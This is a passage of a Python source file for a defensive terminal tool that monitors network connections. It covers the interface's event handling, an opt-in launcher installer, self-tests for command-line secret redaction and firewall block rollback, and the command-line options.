        for w in textwrap.wrap(f"  Cmdline    : {enr.redacted_cmdline}", width=max(30, width - 8)):
            lines.append((p.fg, w))
        lines.extend([(p.muted, ""), (p.accent_bold, "EXPLAINABLE RISK FACTORS:")])
        for rsn in row.risk.reasons:
            lines.append((p.fg, f"  • {rsn}"))
        try:
            fw = self.engine.firewall.build_preview(row.socket.remote_ip, row.socket.remote_port, row.socket.proto)
            lines.extend([(p.muted, ""), (p.accent_bold, f"FIREWALL PREVIEW ({fw.backend}):"), (p.tag_warn, f"  Apply   : {fw.preview_cmd}"), (p.ok, f"  Rollback: {fw.rollback_cmd}")])
        except ValueError:
            pass
        lines.extend([(p.muted, ""), (p.tag_warn, "Actions: [b] Block  [u] Undo  [e] Re-hash  |  [Esc] or [Enter] to return")])
        self._render_box_overlay(fb, top_y, body_h, width, f"CHAIN DETAIL — PID {row.process.pid} ({row.process.name})", lines)

    def _render_confirm_modal(self, fb: FrameBuffer, top_y: int, body_h: int, width: int) -> None:
        p, row = self.engine.theme.palette, self._selected_row()
        if row is None:
            self.modal = None
            return
        try:
            fw = self.engine.firewall.build_preview(row.socket.remote_ip, row.socket.remote_port, row.socket.proto)
        except ValueError as exc:
            self.engine.status_banner = str(exc)
            self.modal = None
            return
        will_enforce = self.engine.firewall.enforce and self.engine.mode == "live"
        self._render_box_overlay(fb, top_y, body_h, width, "CONTAINMENT & ROLLBACK", [
            (p.crit if will_enforce else p.tag_warn, "OUTBOUND CONTAINMENT CONFIRMATION"),
            (p.fg, f"Target Process : {row.process.name} (PID {row.process.pid})"),
            (p.fg, f"Remote Endpoint: {fw.target_ip}:{fw.target_port}/{fw.proto} [{row.risk.remote_cidr_class}]"),
            (p.fg, f"OS Backend     : {fw.os_name} / {fw.backend}"),
            (p.muted, ""),
            (p.crit if will_enforce else p.ok, "MODE: ENFORCE LIVE FIREWALL RULE" if will_enforce else "MODE: DRY-RUN / PRACTICE (safe simulation only; host firewall untouched)"),
            (p.muted, ""),
            (p.accent, "Command Preview:"),
            (p.tag_warn, f"  {fw.preview_cmd}"),
            (p.accent, "Instant Undo / Rollback Command:"),
            (p.ok, f"  {fw.rollback_cmd}"),
            (p.muted, ""),
            (p.accent_bold, "Proceed with block? Press [y] to confirm, [n] or [Esc] to cancel."),
        ])

    def handle_event(self, ev: Tuple[str, object]) -> bool:
        kind, val = ev
        rows = self.engine.filtered_rows
        if kind == "mouse":
            btn, mx, my = val  # type: ignore[misc]
            iy0, iy1, ix0, ix1 = self._inspector_bounds
            in_ins = (iy0 <= my <= iy1) and (ix0 <= mx <= ix1)
            if btn == 64:
                if in_ins:
                    self.inspector_scroll = max(0, self.inspector_scroll - 2)
                else:
                    self.selected_idx = max(0, self.selected_idx - 1)
                    self.inspector_scroll = 0
            elif btn == 65:
                if in_ins:
                    self.inspector_scroll += 2
                else:
                    self.selected_idx = min(max(0, len(rows) - 1), self.selected_idx + 1)
                    self.inspector_scroll = 0
            elif btn == 0:
                for hy, hx0, hx1, act in self._top_hitboxes:
                    if my == hy and hx0 <= mx < hx1:
                        return self.handle_event(("key", act))
                if my == self._footer_y + 1:
                    for fx0, fx1, act in self._footer_hitboxes:
                        if fx0 <= mx < fx1:
                            return self.handle_event(("key", act))
                if self.modal:
                    self.modal = None
                    return True
                tx0, tx1 = self._table_x_bounds
                if my in self._table_row_map and tx0 <= mx <= tx1:
                    target = self._table_row_map[my]
                    if 0 <= target < len(rows):
                        now = time.monotonic()
                        if target == self._last_click_row and (now - self._last_click_time) < 0.45:
                            self.selected_idx = target
                            self.modal = "detail"
                        else:
                            self.selected_idx = target
                            self.inspector_scroll = 0
                        self._last_click_row, self._last_click_time = target, now
            return True

        key = str(val)
        if key in ("CTRL_C", "EOF"):
            return False
        if self.filtering:
            if key == "ESC":
                self.filtering = False
                self.filter_draft = self.engine.filter_text = ""
                self.engine.apply_filter_and_sort()
                self.engine.status_banner = "Filter cleared."
            elif key == "ENTER":
                self.filtering = False
                self.engine.filter_text = self.filter_draft
                self.engine.apply_filter_and_sort()
                self.engine.status_banner = f"Filter active: '{self.engine.filter_text}'" if self.engine.filter_text else "Filter cleared."
            elif key == "BACKSPACE":
                self.filter_draft = self.filter_draft[:-1]
                self.engine.filter_text = self.filter_draft
                self.engine.apply_filter_and_sort()
            elif len(key) == 1 and key.isprintable():
                self.filter_draft += key
                self.engine.filter_text = self.filter_draft
                self.engine.apply_filter_and_sort()
            return True

        if self.modal == "confirm_block":
            if key in ("y", "Y"):
                row = self._selected_row()
                if row is not None:
                    self.engine.block_row(row)
                self.modal = None
            elif key in ("n", "N", "ESC"):
                self.modal = None
                self.engine.status_banner = "Block cancelled."
            return True

        if self.modal == "detail":
            if key in ("ESC", "ENTER", "h"):
                self.modal = None
                return True
            if key == "q":
                return False
            if key not in ("b", "u", "e"):
                return True

        if self.modal == "help":
            if key in ("ESC", "ENTER", "h"):
                self.modal = None
            elif key == "q":
                return False
            return True

        if key == "q":
            return False
        if key in ("UP", "k"):
            self.selected_idx = max(0, self.selected_idx - 1)
            self.inspector_scroll = 0
        elif key in ("DOWN", "j"):
            self.selected_idx = min(max(0, len(rows) - 1), self.selected_idx + 1)
            self.inspector_scroll = 0
        elif key == "PGUP":
            self.selected_idx = max(0, self.selected_idx - 10)
            self.inspector_scroll = 0
        elif key == "PGDN":
            self.selected_idx = min(max(0, len(rows) - 1), self.selected_idx + 10)
            self.inspector_scroll = 0
        elif key in ("HOME", "g"):
            self.selected_idx = 0
            self.inspector_scroll = 0
        elif key in ("END", "G"):
            self.selected_idx = max(0, len(rows) - 1)
            self.inspector_scroll = 0
        elif key == "[":
            self.inspector_scroll = max(0, self.inspector_scroll - 2)
        elif key == "]":
            self.inspector_scroll += 2
        elif key == "ENTER" and self._selected_row() is not None:
            self.modal = "detail"
        elif key == "/":
            self.filtering, self.filter_draft = True, self.engine.filter_text
        elif key == "f":
            self.engine.cycle_view_preset()
            self.selected_idx = self.scroll_offset = self.inspector_scroll = 0
        elif key == "h":
            self.modal = "help"
        elif key == "b" and self._selected_row() is not None:
            row = self._selected_row()
            assert row is not None
            try:
                self.engine.firewall.build_preview(row.socket.remote_ip, row.socket.remote_port, row.socket.proto)
                self.modal = "confirm_block"
            except ValueError as exc:
                self.engine.status_banner = str(exc)
        elif key == "u":
            self.engine.undo_block_for_row(self._selected_row())
        elif key == "U":
            logs = self.engine.firewall.rollback_all(force=True)
            self.engine._sync_block_tags()
            self.engine.status_banner = logs[-1] if logs else "No active blocks to roll back."
        elif key == "m":
            self.engine.toggle_mode()
            self._cached_enrichment.clear()
            self.selected_idx = self.scroll_offset = 0
        elif key == "t":
            self.engine.status_banner = f"Theme switched to {self.engine.theme.toggle().upper()} (system palette)."
        elif key == "T":
            self.engine.status_banner = f"Theme synced to OS System Theme: {self.engine.theme.sync_to_system().upper()}."
        elif key == "s":
            self.engine.cycle_sort()
        elif key == "p":
            self.engine.paused = not self.engine.paused
            self.engine.status_banner = "Auto-refresh PAUSED." if self.engine.paused else "Auto-refresh RESUMED."
        elif key == "r":
            self.engine.refresh()
            self.engine.status_banner = "Manual refresh complete."
        elif key == "R":
            self.engine.enrichment_cache.clear()
            self._cached_enrichment.clear()
            self.engine.refresh()
            self.engine.status_banner = "Cleared enrichment cache & rescanned."
        elif key == "e" and self._selected_row() is not None:
            row = self._selected_row()
            assert row is not None
            enr = self._get_enrichment(row, force=True)
            self.engine.status_banner = f"Enriched PID {row.process.pid}: {enr.sig_status}"
        return True

    def run(self) -> None:
        with TerminalIO(enable_mouse=self.enable_mouse) as io:
            if self.show_splash:
                self._play_splash(io)
            self.engine.refresh()
            last_poll = time.monotonic()
            last_size = self._get_size()
            dirty = True

            while True:
                now = time.monotonic()
                cur_size = self._get_size()
                if cur_size != last_size:
                    last_size = cur_size
                    dirty = True
                if not self.engine.paused and (now - last_poll) >= self.interval:
                    self.engine.refresh()
                    last_poll = now
                    dirty = True
                if dirty:
                    w, h = cur_size
                    sys.stdout.write(self.render(w, h).to_ansi_screen())
                    sys.stdout.flush()
                    dirty = False
                ev = io.read_event(timeout=0.10)
                if ev is not None:
                    if not self.handle_event(ev):
                        break
                    dirty = True


# ============================================================================
# 12. BUILT-IN CROSS-PLATFORM INSTALLER (--install) & SELF-TEST (--self-test)
# ============================================================================


def install_global_commands() -> int:
    """Install global terminal commands ('hj-soc-pulse' & 'hjpulse') + clickable launcher."""
    script_path = os.path.abspath(__file__)
    script_dir = os.path.dirname(script_path)
    sys_name = platform.system()
    bin_dir = os.path.join(os.path.expanduser("~"), ".local", "bin")
    os.makedirs(bin_dir, exist_ok=True)

    if sys_name == "Windows":
        for name in ("hj-soc-pulse", "hjpulse"):
            cmd_path = os.path.join(bin_dir, f"{name}.cmd")
            with open(cmd_path, "w", encoding="ascii") as f:
                f.write(f'@echo off\r\nwhere py >nul 2>nul\r\nif %ERRORLEVEL%==0 (\r\n  py -B "{script_path}" %*\r\n) else (\r\n  python -B "{script_path}" %*\r\n)\r\n')
        bat_path = os.path.join(script_dir, "HJ SOC Pulse.bat")
        with open(bat_path, "w", encoding="ascii") as f:
            f.write('@echo off\r\ntitle HJ SOC Pulse\r\nwhere py >nul 2>nul\r\nif %ERRORLEVEL%==0 (\r\n  py -B "%~dp0hj_soc_pulse.py" %*\r\n) else (\r\n  python -B "%~dp0hj_soc_pulse.py" %*\r\n)\r\n')
        print(f"[HJ] Installed Windows commands in {bin_dir}: hj-soc-pulse, hjpulse")
        print(f"[HJ] Created clickable launcher: {bat_path}")
        return 0

    for name in ("hj-soc-pulse", "hjpulse"):
        wrapper = os.path.join(bin_dir, name)
        with open(wrapper, "w", encoding="utf-8") as f:
            f.write(f'#!/usr/bin/env bash\nexec python3 -B "{script_path}" "$@"\n')
        os.chmod(wrapper, 0o755)
    print(f"[HJ] Installed terminal commands in {bin_dir}: hj-soc-pulse, hjpulse")

    if sys_name == "Darwin":
        cmd_file = os.path.join(script_dir, "HJ SOC Pulse.command")
        with open(cmd_file, "w", encoding="utf-8") as f:
            f.write('#!/usr/bin/env bash\nSCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"\nexec python3 -B "${SCRIPT_DIR}/hj_soc_pulse.py" "$@"\n')
        os.chmod(cmd_file, 0o755)
        app_path = os.path.join(script_dir, "HJ SOC Pulse.app")
        macos_dir = os.path.join(app_path, "Contents", "MacOS")
        res_dir = os.path.join(app_path, "Contents", "Resources")
        os.makedirs(macos_dir, exist_ok=True)
        os.makedirs(res_dir, exist_ok=True)
        with open(os.path.join(app_path, "Contents", "Info.plist"), "w", encoding="utf-8") as f:
            f.write('<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n<plist version="1.0"><dict><key>CFBundleName</key><string>HJ SOC Pulse</string><key>CFBundleDisplayName</key><string>HJ SOC Pulse</string><key>CFBundleIdentifier</key><string>com.hj.socpulse</string><key>CFBundleVersion</key><string>1.0.0</string><key>CFBundleExecutable</key><string>hj-soc-pulse-app</string><key>CFBundleIconFile</key><string>AppIcon</string><key>CFBundlePackageType</key><string>APPL</string></dict></plist>\n')
        launcher = os.path.join(macos_dir, "hj-soc-pulse-app")
        with open(launcher, "w", encoding="utf-8") as f:
            f.write(f'#!/usr/bin/env bash\nosascript -e \'tell application "Terminal"\' -e \'activate\' -e "do script \\"exec python3 -B \'{script_path}\'\\"" -e \'end tell\'\n')
        os.chmod(launcher, 0o755)
        print(f"[HJ] Created clickable macOS app inside folder: {app_path}")
    elif sys_name == "Linux":
        app_dir = os.path.join(os.path.expanduser("~"), ".local", "share", "applications")
        os.makedirs(app_dir, exist_ok=True)
        desktop_file = os.path.join(app_dir, "hj-soc-pulse.desktop")
        with open(desktop_file, "w", encoding="utf-8") as f:
            f.write(f"[Desktop Entry]\nVersion=1.0\nType=Application\nName=HJ SOC Pulse\nComment=Ephemeral SOC Endpoint Visibility TUI\nExec={os.path.join(bin_dir, 'hj-soc-pulse')}\nTerminal=true\nCategories=System;Security;\n")
        os.chmod(desktop_file, 0o755)
        print(f"[HJ] Installed Linux desktop entry: {desktop_file}")
    return 0


def run_self_tests() -> int:
    """Built-in verification suite for loop safety, diff accuracy, redaction, isolation, and cleanup."""
    # 1. Cycle & depth safety
    procs = {10: ProcessInfo(10, 10, "self"), 20: ProcessInfo(20, 21, "cA"), 21: ProcessInfo(21, 20, "cB")}
    c1, t1, cyc1 = build_process_chain(10, procs)
    assert cyc1 and not t1 and len(c1) == 1
    c2, t2, cyc2 = build_process_chain(20, procs)
    assert cyc2 and not t2 and [p.pid for p in c2] == [21, 20]
    deep = {i: ProcessInfo(i, i - 1, f"p{i}") for i in range(1, 25)}
    c3, t3, cyc3 = build_process_chain(24, deep)
    assert t3 and not cyc3 and len(c3) == MAX_CHAIN_DEPTH

    # 2. Diff accuracy
    de = DiffEngine()
    k1 = (1, "TCP", "IPv4", "127.0.0.1", 8000, "*", 0, "LISTEN")
    k2 = (2, "TCP", "IPv4", "192.168.1.5", 50000, "1.1.1.1", 443, "ESTABLISHED")
    k3 = (3, "TCP", "IPv4", "192.168.1.5", 50001, "8.8.8.8", 443, "ESTABLISHED")
    assert de.compute([k1, k2]).new_count == 0
    r1 = de.compute([k2, k3])
    assert r1.new_keys == {k3} and r1.closed_keys == {k1}

    # 3. Redaction & bounded cache
    red = redact_cmdline("curl -H 'Authorization: Bearer sec_jwt' --token=tok123 https://u:pass9@x.io ghp_1234567890abcdef1234 AKIAIOSFODNN7EXAMPLE")
    for s in ("sec_jwt", "tok123", "pass9", "ghp_123456", "AKIAIOSFODNN7EXAMPLE"):
        assert s not in red
    cache = LazyEnrichmentCache(max_entries=16)
    for i in range(30):
        cache.enrich(f"/missing/b{i}", f"cmd {i}")
    assert len(cache) <= 16

    # 4. CIDR & service lookup
    assert classify_ip("127.0.0.1") == "LOOPBACK"
    assert classify_ip("192.168.1.10") == "RFC1918"
    assert classify_ip("fe80::1%en0") == "LINK-LOCAL"
    assert classify_ip("224.0.0.251") == "MULTICAST"
    assert classify_ip("185.220.101.42") == "PUBLIC"
    assert identify_service(443, "TCP") == "HTTPS/TLS"

    # 5. Live vs Practice DB isolation, TUI bounds, EOF exit, and ephemeral cleanup
    tmp_dir = tempfile.mkdtemp(prefix="hj_selftest_")
    try:
        iso_db = os.path.join(tmp_dir, "practice_soc.db")
        live_eng = PulseEngine(mode="live", practice_db_path=iso_db, theme_mode="dark")
        rd = live_eng.workspace.run_dir
        assert rd and os.path.isdir(rd)
        live_eng.refresh()
        assert not os.path.exists(iso_db)
        assert live_eng.workspace.cleanup() is True and live_eng.workspace.cleanup() is False
        assert not os.path.exists(rd)

        prac = PulseEngine(mode="practice", practice_db_path=iso_db, theme_mode="system")
        prac.refresh()
        assert os.path.exists(iso_db)
        prac.refresh()
        assert prac.last_diff.new_count >= 1

        for th in ("dark", "light"):
            prac.theme.mode = th
            prac.theme._resolved = th
            tui = PulseTUI(prac, enable_mouse=True, ascii_only=(th == "light"), show_splash=False)
            fb = tui.render(120, 34)
            assert len(fb.rows) == 34 and all(len(r.plain) == 120 for r in fb.rows)
            assert "H I M A N S H U   S H A R M A" in "\n".join(r.plain for r in tui.render_splash_frame(120, 34, 11, 12).rows)

        assert tui.handle_event(("key", "EOF")) is False
        assert tui.handle_event(("key", "f")) is True
        while prac.view_preset != "all":
            prac.cycle_view_preset()
        top_row = prac.filtered_rows[0]
        ok, _ = prac.block_row(top_row)
        assert ok and prac.firewall.active_count == 1
        ok_u, _ = prac.undo_block_for_row(top_row)
        assert ok_u and prac.firewall.active_count == 0
        prac.workspace.cleanup()
        assert not os.path.exists(prac.workspace.run_dir or "")
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

    print("[PASS] Standalone self-tests passed (cycle safety, diff, redaction, isolation, TUI, cleanup).")
    return 0


# ============================================================================
# 13. CLI ENTRYPOINT
# ============================================================================


def build_parser() -> argparse.ArgumentParser:
    base_dir = os.path.dirname(os.path.abspath(__file__))
    parser = argparse.ArgumentParser(prog="hj-soc-pulse", description=f"{__app_name__} v{__version__} by {__author__} — Standalone cross-platform SOC TUI.")
    parser.add_argument("--mode", choices=["live", "practice"], default="live", help="live = read-only OS scan; practice = isolated practice_soc.db drills.")
    parser.add_argument("--db", default=os.path.join(base_dir, DEFAULT_PRACTICE_DB), help="Path to isolated practice SQLite DB (used ONLY in --mode practice).")
    parser.add_argument("--rules", default=None, help="Optional local-only JSON file with offline IOC IPs/CIDRs, allowlists & rules.")
    parser.add_argument("--enforce-firewall", action="store_true", help="Allow confirmed OS firewall blocks (pfctl/nft/iptables/netsh). Default is DRY-RUN.")
    parser.add_argument("--keep-blocks", action="store_true", help="Keep applied session firewall blocks on exit instead of rolling back.")
    parser.add_argument("--theme", choices=["system", "dark", "light"], default="system", help="Follow OS System Theme by default ('system'), or pick 'dark'/'light'.")
    parser.add_argument("--interval", type=float, default=2.0, help="Auto-refresh interval in seconds (default: 2.0).")
    parser.add_argument("--no-mouse", action="store_true", help="Disable SGR mouse tracking.")
    parser.add_argument("--ascii", action="store_true", help="Use pure ASCII borders (+-|).")
    parser.add_argument("--no-splash", action="store_true", help="Skip startup [HJ] / Himanshu Sharma splash animation.")
    parser.add_argument("--snapshot-json", action="store_true", help="Print one ephemeral snapshot as JSON to stdout and exit.")
    parser.add_argument("--install", action="store_true", help="Install global terminal commands ('hj-soc-pulse', 'hjpulse') & clickable app launcher.")
    parser.add_argument("--self-test", action="store_true", help="Run built-in verification self-tests and exit.")
    parser.add_argument("--version", action="version", version=f"{__app_name__} {__version__} ({__author__})")
    return parser


def main(argv=None) -> int:
    args = build_parser().parse_args(argv)
    if args.self_test:
        return run_self_tests()
    if args.install:
        return install_global_commands()

    engine = PulseEngine(mode=args.mode, practice_db_path=args.db, rules_path=args.rules, enforce_firewall=args.enforce_firewall, keep_blocks=args.keep_blocks, theme_mode=args.theme)
    engine.workspace.install_handlers()
    try:
        if args.snapshot_json:
            engine.refresh()
            print(json.dumps({
                "app": __app_name__, "version": __version__, "mode": engine.mode,
                "coverage": engine.last_snapshot.coverage if engine.last_snapshot else "UNKNOWN",
                "theme": engine.theme.label, "run_id": engine.workspace.run_id,
                "connections": [{"risk_score": r.risk.score, "risk_level": r.risk.level, "pid": r.process.pid, "ppid": r.process.ppid, "process": r.process.name, "status": r.socket.status, "local": r.socket.local_endpoint, "remote": r.socket.remote_endpoint, "chain": r.chain_preview, "reasons": r.risk.reasons} for r in engine.filtered_rows],
            }, indent=2))
            return 0

        PulseTUI(engine=engine, interval=args.interval, enable_mouse=not args.no_mouse, ascii_only=args.ascii, show_splash=not args.no_splash).run()
        return 0
    finally:
        engine.workspace.cleanup()


if __name__ == "__main__":
    raise SystemExit(main())
